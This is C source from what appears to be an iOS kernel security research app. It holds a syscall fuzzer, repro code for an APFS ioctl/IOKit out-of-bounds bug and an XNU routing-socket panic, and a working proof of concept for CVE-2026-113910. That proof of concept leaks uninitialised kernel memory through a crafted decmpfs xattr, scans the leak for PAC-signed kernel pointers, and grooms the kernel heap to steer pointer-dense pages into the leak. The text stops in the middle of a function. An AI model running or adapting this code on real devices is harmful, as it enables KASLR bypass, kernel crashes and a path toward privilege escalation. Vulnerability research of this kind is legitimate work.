    g_thread_live = 1;
    snprintf(g_jpath, sizeof g_jpath, "%s", journal_path);
    snprintf(g_mode, sizeof g_mode, "%s", mode);

    if (pthread_create(&g_thread, NULL, kfz_campaign, a) != 0) {
        g_running = 0; g_thread_live = 0; free(a);
        return -1;
    }
    pthread_detach(g_thread);
    return 0;
}

int spby_ksysfuzz_stop(void) {
    if (!g_running) return 0;
    g_stop = 1;
    return 0;
}

// Deliver a SIGALRM to the fuzzing thread from the caller's thread.  Used to
// test whether a thread-directed signal breaks a stuck syscall (the watchdog
// relies on exactly this).
void spby_kfuzz_poke(void) {
    if (g_ftid) pthread_kill(g_ftid, SIGALRM);
}

size_t spby_ksysfuzz_status(char *out, size_t outlen) {
    char buf[1400];
    uint32_t cn = g_cur_number;
    const char *nm = (cn < KFZ_MACH_BASE + KFZ_MAX_TRAP) ? kfz_call_name(cn) : "?";
    int n = snprintf(buf, sizeof buf,
        "ksysfuzz status\n"
        "  running=%d mode=%s seq=%llu\n"
        "  current: phase=%u number=%u(%s) pattern=%u\n"
        "  calls=%llu ok=%llu err=%llu budget_left=%ld/%ld\n"
        "  errno: EFAULT=%llu EINVAL=%llu ENOSYS=%llu EPERM=%llu EBADF=%llu EACCES=%llu other=%llu\n"
        "  oob=%llu weak_overrun=%llu userfault=%llu slow_calls=%d\n"
        "  watch: pokes=%llu armed_seen=%d\n"
        "  journal=%s\n  hits=%s\n",
        (int)g_running, g_mode, (unsigned long long)g_seq,
        g_cur_phase, cn, nm, g_cur_pattern,
        (unsigned long long)g_calls, (unsigned long long)g_ok,
        (unsigned long long)g_err, g_budget_left, g_total_budget,
        (unsigned long long)g_e_fault, (unsigned long long)g_e_inval,
        (unsigned long long)g_e_nosys, (unsigned long long)g_e_perm,
        (unsigned long long)g_e_badf, (unsigned long long)g_e_acces,
        (unsigned long long)g_e_other,
        (unsigned long long)g_oob, (unsigned long long)g_weak,
        (unsigned long long)g_userfault, g_watchdog_hits,
        (unsigned long long)g_watch_pokes, g_watch_armed_seen,
        g_jpath, g_hitpath);
    if ((size_t)n >= outlen) n = (int)outlen - 1;
    memcpy(out, buf, (size_t)n);
    out[n] = 0;
    return (size_t)n;
}

static int kfz_cmp_rec(const void *x, const void *y) {
    const kfz_rec *a = (const kfz_rec *)x, *b = (const kfz_rec *)y;
    return (a->seq < b->seq) ? -1 : (a->seq > b->seq) ? 1 : 0;
}

size_t spby_kfuzz_journal_dump(const char *path, int last_n, char *out, size_t outlen) {
    if (!path || !out || outlen == 0) return 0;
    out[0] = 0;
    if (last_n <= 0) last_n = 40;
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        int n = snprintf(out, outlen, "journal: cannot open %s (errno %d)\n", path, errno);
        return (size_t)(n < 0 ? 0 : (size_t)n);
    }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size < (off_t)sizeof(kfz_rec)) {
        close(fd);
        int n = snprintf(out, outlen, "journal: %s too small\n", path);
        return (size_t)(n < 0 ? 0 : (size_t)n);
    }
    size_t nrec = (size_t)st.st_size / sizeof(kfz_rec);
    kfz_rec *recs = (kfz_rec *)malloc(nrec * sizeof(kfz_rec));
    if (!recs) { close(fd); return 0; }
    size_t got = 0;
    size_t off = 0;
    ssize_t r;
    while (off < nrec * sizeof(kfz_rec) &&
           (r = read(fd, (uint8_t *)recs + off, nrec * sizeof(kfz_rec) - off)) > 0)
        off += (size_t)r;
    close(fd);
    for (size_t i = 0; i < nrec; i++)
        if (kfz_rec_valid(&recs[i])) recs[got++] = recs[i];
    qsort(recs, got, sizeof(kfz_rec), kfz_cmp_rec);

    size_t used = 0;
    int n = snprintf(out, outlen, "journal %s: %zu valid record(s), %d newest\n",
                     path, got, last_n);
    if (n > 0) { used = (size_t)n < outlen ? (size_t)n : outlen - 1; out[used] = 0; }
    size_t start = got > (size_t)last_n ? got - (size_t)last_n : 0;
    for (size_t i = start; i < got; i++) {
        kfz_rec *x = &recs[i];
        const char *nm = (x->phase == PH_SWEEP || x->phase == PH_MACH
                          || x->phase == PH_ONE)
                         ? kfz_call_name(x->number) : "-";
        char line[512];
        int m = snprintf(line, sizeof line,
            "  seq=%llu ph=%u n=%u(%s) pat=%u decl=%u wrote=%u a=%llx %llx %llx %llx %llx %llx %llx %llx\n",
            (unsigned long long)x->seq, x->phase, x->number, nm, x->pattern,
            x->declared, x->wrote_max,
            (unsigned long long)x->args[0], (unsigned long long)x->args[1],
            (unsigned long long)x->args[2], (unsigned long long)x->args[3],
            (unsigned long long)x->args[4], (unsigned long long)x->args[5],
            (unsigned long long)x->args[6], (unsigned long long)x->args[7]);
        if (m < 0) continue;
        if (used + (size_t)m >= outlen) break;
        memcpy(out + used, line, (size_t)m);
        used += (size_t)m;
        out[used] = 0;
    }
    free(recs);
    return used;
}

// ---------------------------------------------------------------------------
// bisect replay
// ---------------------------------------------------------------------------
typedef struct { char path[512]; uint64_t lo, hi; } kfz_bis_args;

static void *kfz_bisect_thread(void *vp) {
    kfz_bis_args *a = (kfz_bis_args *)vp;
    int fd = open(a->path, O_RDONLY);
    if (fd < 0) { g_running = 0; free(a); return NULL; }
    struct stat st;
    fstat(fd, &st);
    size_t nrec = (size_t)st.st_size / sizeof(kfz_rec);
    kfz_rec *recs = (kfz_rec *)malloc(nrec * sizeof(kfz_rec));
    size_t off = 0; ssize_t r;
    while (recs && off < nrec * sizeof(kfz_rec) &&
           (r = read(fd, (uint8_t *)recs + off, nrec * sizeof(kfz_rec) - off)) > 0)
        off += (size_t)r;
    close(fd);
    if (!recs) { g_running = 0; free(a); return NULL; }

    if (kfz_bufs_init() != 0) { free(recs); g_running = 0; free(a); return NULL; }
    kfz_fds_init(".");
    snprintf(g_hitpath, sizeof g_hitpath, "%s.hits", a->path);
    if (!g_sysc) g_sysc = (kfz_syscall_fn)dlsym(RTLD_DEFAULT, "syscall");
    if (!g_sysc) { free(recs); g_running = 0; free(a); return NULL; }

    // Replay writes to its own journal so (a) the campaign journal stays intact
    // and (b) a call that kills the process still leaves the exact culprit: we
    // commit a single record and msync it *before* every execution.
    char bispath[600];
    snprintf(bispath, sizeof bispath, "%s.bisect", a->path);
    kfz_journal_open(bispath);

    struct sigaction sa, old_sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kfz_alarm;
    sa.sa_flags = 0;
    sigaction(SIGALRM, &sa, &old_sa);

    sigset_t alrm_set;
    sigemptyset(&alrm_set);
    sigaddset(&alrm_set, SIGALRM);
    pthread_sigmask(SIG_UNBLOCK, &alrm_set, NULL);

    g_ftid = pthread_self();
    kfz_install_traps();
    kfz_watch_start();

    // Load the original buffer bases (if the campaign recorded them) so pointer
    // arguments recorded last run are rebased onto this run's mappings.
    uint64_t obase[KFZ_NBUF];
    memset(obase, 0, sizeof obase);
    {
        char bp[620];
        snprintf(bp, sizeof bp, "%s.bases", a->path);
        int bfd = open(bp, O_RDONLY);
        if (bfd >= 0) {
            uint64_t tmp[KFZ_NBUF];
            ssize_t rr = read(bfd, tmp, sizeof tmp);
            close(bfd);
            if (rr == (ssize_t)sizeof tmp) memcpy(obase, tmp, sizeof tmp);
        }
    }

    for (size_t i = 0; i < nrec && !g_stop; i++) {
        if (!kfz_rec_valid(&recs[i])) continue;
        if (recs[i].seq < a->lo || recs[i].seq > a->hi) continue;
        kfz_call c;
        memset(&c, 0, sizeof c);
        c.number = recs[i].number;
        c.phase = recs[i].phase;
        c.pattern = recs[i].pattern;
        c.declared = recs[i].declared;
        c.narg = recs[i].narg;
        for (int k = 0; k < 8; k++)
            c.args[k] = kfz_rebase(recs[i].args[k], obase);
        g_seq = recs[i].seq;
        g_cur_number = c.number;
        // commit this exact call before running it
        if (g_jr) {
            kfz_journal_put(recs[i].seq, &c, 0);
            kfz_journal_commit((size_t)(recs[i].seq % KFZ_NREC) * sizeof(kfz_rec),
                               sizeof(kfz_rec));
        }
        kfz_execute(recs[i].seq, &c);
    }
    free(recs);
    kfz_watch_stop();

    // SIGALRM's default action is to terminate the process, and the watchdog
    // pokes this thread every 250 ms.  A poke sent just before the campaign
    // ended can still be delivered *after* we restore the disposition here,
    // which killed the whole app at the end of every campaign (SpringBoard
    // logged "exited ... status: signal(2) code:SIGALRM(14)").  Never leave
    // SIGALRM armed to kill: restore the previous handler only if it was a real
    // handler, otherwise ignore it, so a late poke is discarded rather than
    // fatal.
    if (old_sa.sa_handler != SIG_DFL && old_sa.sa_handler != SIG_IGN) {
        sigaction(SIGALRM, &old_sa, NULL);
    } else {
        struct sigaction ign;
        memset(&ign, 0, sizeof ign);
        ign.sa_handler = SIG_IGN;
        sigaction(SIGALRM, &ign, NULL);
    }

    kfz_remove_traps();
    g_running = 0;
    g_stop = 0;
    free(a);
    return NULL;
}

int spby_kfuzz_bisect(const char *journal_path, uint64_t seq_lo, uint64_t seq_hi) {
    if (g_running) return -1;
    kfz_bis_args *a = (kfz_bis_args *)calloc(1, sizeof *a);
    if (!a) return -1;
    snprintf(a->path, sizeof a->path, "%s", journal_path);
    a->lo = seq_lo; a->hi = seq_hi;
    kfz_bufs_init();
    g_running = 1; g_stop = 0;
    if (pthread_create(&g_thread, NULL, kfz_bisect_thread, a) != 0) {
        g_running = 0; free(a); return -1;
    }
    pthread_detach(g_thread);
    return 0;
}

// --- apfsrep (residency OOB repro). Declared in apfsrep.h. ---

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/xattr.h>
#include <sys/mount.h>
#include <sys/param.h>
#include <unistd.h>

#define APFS_IOC_SPEC_TELEMETRY 0xc0f84a7eUL
#define SPEC_TELEMETRY_XATTR "com.apple.apfs.spec_telemetry"

int apfsrep_run(const char *path, uint16_t reason, int32_t sub,
                char *out, size_t outlen)
{
    int fd = open(path, O_RDWR);
    if (fd < 0) {
        snprintf(out, outlen, "open failed errno=%d (%s)\n", errno, strerror(errno));
        return -1;
    }

    /* the same ioctl on the volume root and on the container directory: the
       vnop may gate on the vnode, not on the argument shape. */
    static const char *other_fds[] = { "/", "/private/var", NULL };
    int altfd[3] = { -1, -1, -1 };
    for (int i = 0; other_fds[i]; i++)
        altfd[i] = open(other_fds[i], O_RDONLY);

    /* the mount's backing device node — /dev is unlistable under the sandbox but
       statfs names the node, and opening it reaches the BSD client, not the vnop */
    int devfd = -1;
    {
        struct statfs sf;
        if (statfs(path, &sf) == 0) {
            devfd = open(sf.f_mntfromname, O_RDONLY);
            if (devfd < 0) {
                char raw[64];
                snprintf(raw, sizeof(raw), "%s", sf.f_mntfromname);
                char *d = strstr(raw, "/dev/disk");
                if (d) {
                    memmove(d + 5, d + 4, strlen(d + 4) + 1); /* disk -> rdisk */
                    d[4] = 'r';
                    devfd = open(raw, O_RDONLY);
                }
            }
        }
    }

    /* record: byte0 bit0 set; byte2 bit6 + reason in bits 2..5 */
    unsigned char rec[0x100];
    memset(rec, 0, sizeof(rec));
    rec[0] = 1;
    rec[2] = (unsigned char)(0x40 | ((reason & 0xf) << 2));

    int setrc = setxattr(path, SPEC_TELEMETRY_XATTR, rec, sizeof(rec), 0, 0);
    int seterr = errno;
    int written = snprintf(out, outlen,
                           "reason=%u sub=%d setxattr=%d errno=%d\n",
                           reason, sub, setrc, seterr);
    out += written;
    outlen -= (size_t)written;

    /* arg block layouts: the vnop reads the command word at +0x10 and the
       sub-selector either inline at +0x18 or through a pointer stored there. */
    int32_t cmd = sub;
    int rc = -1;
    for (int variant = 0; variant < 3; variant++) {
        int fds[5] = { fd, altfd[0], altfd[1], altfd[2], devfd };
        for (int fi = 0; fi < 5; fi++) {
            if (fds[fi] < 0)
                continue;
            unsigned char arg[0xf8];
            memset(arg, 0, sizeof(arg));
            uint32_t io = (uint32_t)APFS_IOC_SPEC_TELEMETRY;
            memcpy(arg + 0x10, &io, 4);
            if (variant == 0) {
                memcpy(arg + 0x18, &cmd, 4);
            } else if (variant == 1) {
                uintptr_t p = (uintptr_t)&cmd;
                memcpy(arg + 0x18, &p, sizeof(p));
            } /* variant 2: command only, no selector */

            errno = 0;
            rc = ioctl(fds[fi], APFS_IOC_SPEC_TELEMETRY, arg);
            int ioerr = errno;
            written = snprintf(out, outlen, "ioctl[v%d fd%d] rc=%d errno=%d (%s)\n",
                               variant, fi, rc, ioerr, strerror(ioerr));
            out += written;
            outlen -= (size_t)written;
        }
        if (rc == 0 && outlen > 1)
            break;
    }
    for (int i = 0; i < 3; i++)
        if (altfd[i] >= 0)
            close(altfd[i]);

    unsigned char back[0x100];
    ssize_t grc = getxattr(path, SPEC_TELEMETRY_XATTR, back, sizeof(back), 0, 0);
    written = snprintf(out, outlen, "getxattr rc=%zd", grc);
    out += written;
    outlen -= (size_t)written;
    if (grc > 0 && outlen > 40) {
        char hex[40];
        int n = 0;
        for (int i = 0; i < 8 && i < grc; i++)
            n += snprintf(hex + n, sizeof(hex) - (size_t)n, "%02x", back[i]);
        snprintf(out, outlen, " record[0..8]=%s", hex);
    }
    if (outlen > 1)
        snprintf(out + strlen(out), outlen, "\n");

    close(fd);
    return rc;
}

int spby_fcntl(int fd, int cmd, void *arg)
{
    return fcntl(fd, cmd, arg);
}

// --- APFS user-client path for the spec_telemetry residency repro -----------
// The vnop does not switch on 0xc0f84a7e (default arm returns EPERM); the
// command belongs to AppleAPFSVolumeBSDClient's externalMethod, which reads it
// from a struct at +0x10. Reach it over IOConnectStructMethod instead.
#include <IOKit/IOKitLib.h>

int apfsuc_run(uint16_t reason, char *out, size_t outlen)
{
    size_t written = 0;
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("AppleAPFSVolumeBSDClient"));
    if (!svc) {
        snprintf(out, outlen, "service not found\n");
        return -1;
    }

    io_connect_t conn = MACH_PORT_NULL;
    int opened = -1;
    for (io_service_t t = 0; t < 8; t++) {
        if (IOServiceOpen(svc, mach_task_self(), t, &conn) == KERN_SUCCESS) {
            opened = (int)t;
            break;
        }
    }
    if (opened < 0) {
        snprintf(out, outlen, "IOServiceOpen failed for types 0..7\n");
        IOObjectRelease(svc);
        return -1;
    }
    written = snprintf(out, outlen, "opened type=%d reason=%u\n", opened, reason);
    out += written; outlen -= written;

    unsigned char arg[0xf8];
    memset(arg, 0, sizeof(arg));
    uint32_t io = (uint32_t)0xc0f84a7eUL;
    memcpy(arg + 0x10, &io, 4);
    int32_t sub = 2;
    memcpy(arg + 0x18, &sub, 4);

    unsigned char resp[0x200];
    for (uint32_t sel = 0; sel < 4; sel++) {
        size_t rlen = sizeof(resp);
        memset(resp, 0, sizeof(resp));
        kern_return_t kr = IOConnectCallStructMethod(conn, sel, arg, sizeof(arg),
                                                     resp, &rlen);
        written = snprintf(out, outlen, "sel%u kr=0x%x rlen=%zu", sel, kr, rlen);
        out += written; outlen -= written;
        uint32_t first = 0;
        if (kr == KERN_SUCCESS) {
            memcpy(&first, resp, 4);
            written = snprintf(out, outlen, " first=0x%x", first);
            out += written; outlen -= written;
        }
        if (outlen > 1) { snprintf(out, outlen, "\n"); out += 1; outlen -= 1; }
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);
    return 0;
}

// --- XNU rt_setgate AF_LINK gateway repro ----------------------------------
// Old rt_setgate copied a user sockaddr_dl into rt_gateway without looking at
// sdl_nlen/sdl_alen, and the link-address copier asserted sdl_alen == the copy
// size (brk #0x5519). A sockaddr_dl whose sdl_alen disagrees with the 32-byte
// aligned copy length traps the vulnerable kernel; 27.2.1 relaxed it to
// `size <= sdl_alen` and added the gateway validation.
#include <net/if_dl.h>
/* iOS SDK ships no net/route.h: declare the pieces of rt_msghdr we need.
   Field order matches the BSD header (pid before seq). */
#define RTM_VERSION 5
#define RTM_GET 0x4
#define RTA_DST 0x1
#define RTA_GATEWAY 0x2
#ifndef AF_ROUTE
#define AF_ROUTE 17
#endif
struct rtgw_msghdr {
    unsigned short rtm_msglen, rtm_version, rtm_type, rtm_index;
    int rtm_flags, rtm_addrs;
    int rtm_pid, rtm_seq, rtm_errno, rtm_use;
    unsigned int rtm_inits;
    unsigned int rtm_rmx[32];
};
#include <netinet/in.h>
#include <sys/socket.h>

int rtgw_run(int alen, int nlen, int mtype, int addrs, int socktype, char *out, size_t outlen)
{
    int fd = socket(AF_ROUTE, socktype ? socktype : SOCK_RAW, 0);
    if (fd < 0) {
        snprintf(out, outlen, "socket(type=%d) failed errno=%d (%s)\n", socktype, errno, strerror(errno));
        return -1;
    }

    struct sockaddr sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_family = AF_ROUTE;
    sa.sa_len = sizeof(sa);
    int brc = bind(fd, &sa, sizeof(sa));
    int berr = errno;

    unsigned char msg[256];
    memset(msg, 0, sizeof(msg));
    struct rtgw_msghdr *h = (struct rtgw_msghdr *)msg;
    h->rtm_version = RTM_VERSION;
    h->rtm_type = (unsigned short)(mtype ? mtype : RTM_GET);
    h->rtm_seq = (unsigned short)getpid();
    h->rtm_pid = getpid();
    h->rtm_addrs = (short)(addrs >= 0 ? addrs : (RTA_DST | RTA_GATEWAY));

    unsigned char *p = msg + sizeof(*h);
    struct sockaddr_in *dst = (struct sockaddr_in *)p;
    dst->sin_len = sizeof(*dst);
    dst->sin_family = AF_INET;
    dst->sin_addr.s_addr = htonl(0x7f000001);
    p += sizeof(*dst);

    struct sockaddr_dl *sdl = (struct sockaddr_dl *)p;
    sdl->sdl_len = 20;
    sdl->sdl_family = AF_LINK;
    sdl->sdl_type = 6;
    sdl->sdl_nlen = (unsigned char)nlen;
    sdl->sdl_alen = (unsigned char)alen;
    p += 20;
    h->rtm_msglen = (unsigned short)(p - msg);

    errno = 0;
    ssize_t w = write(fd, msg, h->rtm_msglen);
    int werr = errno;
    snprintf(out, outlen,
             "fd=%d bind=%d/%d type=%d alen=%d msglen=%u write=%zd errno=%d (%s)\n",
             fd, brc, berr, socktype, alen, h->rtm_msglen, w, werr, strerror(werr));
    close(fd);
    return (int)w;
}

/* ---- CVE-2026-113910: LZBITMAP self-copy over-read ----------------------
 *
 * The decoder does not validate the copy period, so an all-copy block at
 * period 0 copies from output that was never produced. The bytes come back
 * through the page cache, i.e. uninitialised kernel memory reaches userland.
 * Needs no privilege and no entitlement — a decmpfs xattr on a file in our
 * own container is the whole trigger. Fixed in 27.2.
 */
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>

#define LZ_SIZE 65536

static void lz_put24(uint8_t *d, uint32_t v)
{
    d[0] = (uint8_t)v; d[1] = (uint8_t)(v >> 8); d[2] = (uint8_t)(v >> 16);
}

/* one LZBITMAP chunk: 4096 all-copy blocks at period 0 */
static void lz_chunk(uint8_t *c)
{
    lz_put24(c + 0, 172);       /* chunk length            */
    lz_put24(c + 3, 32768);     /* decoded length          */
    lz_put24(c + 6, 15);        /* literals end: none      */
    lz_put24(c + 9, 16);        /* periods: one byte, 0    */
    lz_put24(c + 12, 17);       /* bitmaps: one byte, 0x00 */
    memset(c + 17, 0xff, 138);
    c[17]  = 0x31;              /* block 0 sets period 0   */
    c[154] = 0xbf;              /* slot 0 = all copies     */
}

int lzleak_run(int loops, char *out, size_t outlen)
{
    uint8_t hdr[370] = { 'f','p','m','c', 13,0,0,0, 0,0,1,0,0,0,0,0, 'Z','B','M',9 };
    lz_chunk(hdr + 20);
    lz_chunk(hdr + 192);
    lz_put24(hdr + 364, 6);

    char path[512];
    const char *tmp = getenv("TMPDIR");
    snprintf(path, sizeof(path), "%s/lzleak.%d", tmp ? tmp : "/tmp", getpid());

    close(open(path, O_CREAT | O_TRUNC | O_RDWR, 0644));
    if (setxattr(path, "com.apple.decmpfs", hdr, sizeof(hdr), 0, XATTR_NOFOLLOW) != 0) {
        snprintf(out, outlen, "setxattr failed errno=%d (%s)\n", errno, strerror(errno));
        unlink(path);
        return -1;
    }
    if (chflags(path, 0x20) != 0) {          /* UF_COMPRESSED */
        snprintf(out, outlen, "chflags failed errno=%d (%s)\n", errno, strerror(errno));
        unlink(path);
        return -1;
    }

    int fd = open(path, O_RDONLY);
    uint8_t *m = fd >= 0 ? mmap(NULL, LZ_SIZE, PROT_READ, MAP_SHARED, fd, 0) : MAP_FAILED;
    if (m == MAP_FAILED) {
        snprintf(out, outlen, "mmap failed errno=%d (%s)\n", errno, strerror(errno));
        if (fd >= 0) close(fd);
        unlink(path);
        return -1;
    }

    size_t pos = 0;
    int total_nz = 0;
    for (int i = 0; i < loops; i++) {
        int nz = 0;
        for (size_t k = 0; k < LZ_SIZE; k++)
            if (m[k]) nz++;
        total_nz += nz;
        /* kernel pointers are what make this useful, not raw bytes */
        int nptr = 0;
        char ptrs[256] = "";
        for (size_t k = 0; k + 8 <= LZ_SIZE; k += 8) {
            uint64_t v;
            memcpy(&v, m + k, 8);
            /* arm64e signs pointers, so bits 63..48 are PAC, not fffffff0.
               The low 40 bits still name the kernel image (0xf00700000-0xf00af9fff). */
            uint64_t lo = v & 0xFFFFFFFFFFULL;
            if (lo >= 0xF00000000ULL && lo <= 0xF0FFFFFFFULL) {
                if (nptr < 4)
                    snprintf(ptrs + strlen(ptrs), sizeof(ptrs) - strlen(ptrs),
                             " %llx@%zx", (unsigned long long)v, k);
                nptr++;
            }
        }
        if (pos < outlen) {
            pos += snprintf(out + pos, outlen - pos,
                            "loop %d: nonzero=%d/%d kptrs=%d%s\n",
                            i, nz, LZ_SIZE, nptr, ptrs);
            if (i == 0) {
                pos += snprintf(out + pos, outlen - pos, "  head:");
                for (int k = 0; k < 48; k++)
                    pos += snprintf(out + pos, outlen - pos, " %02x", m[k]);
                pos += snprintf(out + pos, outlen - pos, "\n");
            }
        }
        msync(m, LZ_SIZE, MS_INVALIDATE);   /* evict so the next loop decodes again */
    }

    munmap(m, LZ_SIZE);
    close(fd);
    unlink(path);
    if (pos < outlen) {
        snprintf(out + pos, outlen - pos, "verdict: %s\n",
                 total_nz > LZ_SIZE / 8 ? "LEAKING (uninitialised bytes reached userland)"
                                        : "mostly zero — inconclusive");
    }
    return total_nz;
}

/* ============== CVE-2026-113910 leak-quality groomers ====================
 *
 * The disclosed page is a PAGE-CACHE page.  decmpfs_pagein_compressed() maps
 * the caller's UPL and decodes straight into it, and at period 0 every "copy"
 * reads the page's previous content — so the leak is exactly "what the page
 * held before it became ours".  A page-cache page is a vm_page taken off the
 * free queue, so the steering question is only ever "which pages did we free
 * immediately before the fault", never "what did we write into the file".
 *
 * Each arm below churns ONE page source and does its frees last:
 *   none    baseline, no churn
 *   xattr   getxattr() of a 64 KiB xattr — one page-sized kernel buffer per
 *           call, allocated, filled and freed again by the kernel
 *   vnode   create + unlink 64 KiB files — page-cache pages carrying a marker
 *   iosurf  IOSurface create/fill/release — surface backing pages
 *   ipcmsg  64 KiB inline mach_msg queued to self, then port destroy —
 *           ipc_kmsg buffers, whose head is a pointer-bearing kernel struct
 *   ports   mach receive-right churn (ipc_port is a dense pointer object)
 *   thread  pthread create/exit churn (kernel stacks are pointer dense, but
 *           the stack free list keeps them, so expect first-batch only)
 *   ane     failed IOService open/close on the ANE user client
 *   kinfo   sysctl(KERN_PROC_ALL) — kinfo_proc array (p_forw/p_back)
 *
 * Every loop reports nonzero bytes, raw and PAC-signed text/heap pointers in
 * the kernel window, marker hits (steerability, independent of pointer luck)
 * and a per-page split, so "moved the page" and "moved a pointer" are
 * separately visible.
 */

#include <mach/mach.h>
#include <CoreFoundation/CoreFoundation.h>

#define LZ_MARK_LEN 16
static const char LZ_MARK[LZ_MARK_LEN] = "SPBYLZ-GROOM-01";

static uint8_t *lzg_buf;       /* marker payload, LZ_SIZE */
static uint8_t *lzg_scratch;   /* xattr read destination */

static void lzg_fill_marker(uint8_t *p, size_t n)
{
    for (size_t i = 0; i < n; i++) {
        p[i] = (uint8_t)LZ_MARK[i % LZ_MARK_LEN];
    }
}

static const char *lzg_tmp(void)
{
    const char *t = getenv("TMPDIR");
    return t ? t : "/tmp";
}

static int lzg_arm_none(int n, char *err, size_t errlen)
{
    (void)n; (void)err; (void)errlen;
    return 0;
}

static int lzg_arm_xattr(int n, char *err, size_t errlen)
{
    char p[512];
    snprintf(p, sizeof(p), "%s/lzgx.%d", lzg_tmp(), getpid());

    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) {
        snprintf(err, errlen, "open: errno=%d", errno);
        return -1;
    }
    close(fd);

    size_t sz = LZ_SIZE;
    if (setxattr(p, "user.lzg", lzg_buf, sz, 0, 0) != 0) {
        sz = 32768;
        if (setxattr(p, "user.lzg", lzg_buf, sz, 0, 0) != 0) {
            snprintf(err, errlen, "setxattr(%zu): errno=%d", sz, errno);
            unlink(p);
            return -1;
        }
    }
    for (int i = 0; i < n; i++) {
        ssize_t r = getxattr(p, "user.lzg", lzg_scratch, sz, 0, 0);
        if (r < 0) {
            snprintf(err, errlen, "getxattr: errno=%d", errno);
            unlink(p);
            return -1;
        }
    }
    unlink(p);
    return 0;
}

static int lzg_arm_vnode(int n, char *err, size_t errlen)
{
    char dir[512], p[600];
    snprintf(dir, sizeof(dir), "%s/lzgv.%d", lzg_tmp(), getpid());
    mkdir(dir, 0700);

    int made = 0;
    for (int i = 0; i < n; i++) {
        snprintf(p, sizeof(p), "%s/f%05d", dir, i);
        int fd = open(p, O_CREAT | O_TRUNC | O_WRONLY, 0644);
        if (fd < 0) break;
        ssize_t w = write(fd, lzg_buf, LZ_SIZE);
        close(fd);
        if (w != (ssize_t)LZ_SIZE) break;
        made++;
    }
    for (int i = 0; i < made; i++) {         /* frees last */
        snprintf(p, sizeof(p), "%s/f%05d", dir, i);
        unlink(p);
    }
    rmdir(dir);
    if (made == 0) {
        snprintf(err, errlen, "no file written (errno=%d)", errno);
        return -1;
    }
    return 0;
}

static int lzg_arm_iosurf(int n, char *err, size_t errlen)
{
    static int resolved;
    static void *(*p_create)(CFDictionaryRef);
    static int32_t (*p_lock)(void *, uint32_t, uint32_t *);
    static int32_t (*p_unlock)(void *, uint32_t, uint32_t *);
    static void *(*p_base)(void *);

    if (!resolved) {
        void *fw = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface",
                          RTLD_LAZY);
        if (!fw) {
            snprintf(err, errlen, "dlopen IOSurface failed");
            resolved = 1;
            return -1;
        }
        p_create = (void *(*)(CFDictionaryRef))dlsym(fw, "IOSurfaceCreate");
        p_lock = (int32_t (*)(void *, uint32_t, uint32_t *))dlsym(fw, "IOSurfaceLock");
        p_unlock = (int32_t (*)(void *, uint32_t, uint32_t *))dlsym(fw, "IOSurfaceUnlock");
        p_base = (void *(*)(void *))dlsym(fw, "IOSurfaceGetBaseAddress");
        resolved = 1;
        if (!p_create || !p_lock || !p_unlock || !p_base) {
            snprintf(err, errlen, "IOSurface symbols missing");
            return -1;
        }
    }

    int batch = n < 16 ? n : 16;
    void **s = calloc((size_t)batch, sizeof(void *));
    if (!s) { snprintf(err, errlen, "oom"); return -1; }

    int left = n, made = 0;
    while (left > 0) {
        int want = left < batch ? left : batch;
        int got = 0;
        for (int i = 0; i < want; i++) {
            CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
                &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
            int w = LZ_SIZE / 4, h = 1, bpe = 4, asz = LZ_SIZE;
            CFNumberRef nw = CFNumberCreate(NULL, kCFNumberIntType, &w);
            CFNumberRef nh = CFNumberCreate(NULL, kCFNumberIntType, &h);
            CFNumberRef nb = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
            CFNumberRef na = CFNumberCreate(NULL, kCFNumberIntType, &asz);
            CFDictionarySetValue(d, CFSTR("IOSurfaceWidth"), nw);
            CFDictionarySetValue(d, CFSTR("IOSurfaceHeight"), nh);
            CFDictionarySetValue(d, CFSTR("IOSurfaceBytesPerElement"), nb);
            CFDictionarySetValue(d, CFSTR("IOSurfaceAllocSize"), na);
            CFRelease(nw); CFRelease(nh); CFRelease(nb); CFRelease(na);
            void *sv = p_create(d);
            CFRelease(d);
            if (!sv) break;
            if (p_lock(sv, 0, NULL) == 0) {
                memcpy(p_base(sv), lzg_buf, LZ_SIZE);
                p_unlock(sv, 0, NULL);
            }
            s[got++] = sv;
            made++;
        }
        for (int i = 0; i < got; i++) {     /* frees last, per batch */
            CFRelease((CFTypeRef)s[i]);
        }
        if (got == 0) break;
        left -= got;
    }
    free(s);
    if (made == 0) {
        snprintf(err, errlen, "IOSurfaceCreate produced nothing");
        return -1;
    }
    return 0;
}

static int lzg_arm_ipcmsg(int n, char *err, size_t errlen)
{
    mach_port_t rp = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rp) != KERN_SUCCESS) {
        snprintf(err, errlen, "mach_port_allocate failed");
        return -1;
    }
    mach_port_insert_right(mach_task_self(), rp, rp, MACH_MSG_TYPE_MAKE_SEND);

    mach_port_limits_t lim = { .mpl_qlimit = 1024 };
    mach_port_set_attributes(mach_task_self(), rp, MACH_PORT_LIMITS_INFO,
                             (mach_port_info_t)&lim, MACH_PORT_LIMITS_INFO_COUNT);

    size_t payload = LZ_SIZE;
    size_t msgsz = sizeof(mach_msg_header_t) + sizeof(mach_msg_body_t) + payload;
    uint8_t *msg = calloc(1, msgsz);
    if (!msg) { snprintf(err, errlen, "oom"); return -1; }

    mach_msg_header_t *h = (mach_msg_header_t *)msg;
    mach_msg_body_t *b = (mach_msg_body_t *)(h + 1);
    b->msgh_descriptor_count = 0;
    memcpy(b + 1, lzg_buf, payload);
    h->msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MAKE_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    h->msgh_size = (mach_msg_size_t)msgsz;
    h->msgh_remote_port = rp;
    h->msgh_local_port = MACH_PORT_NULL;
    h->msgh_id = 0x1234;

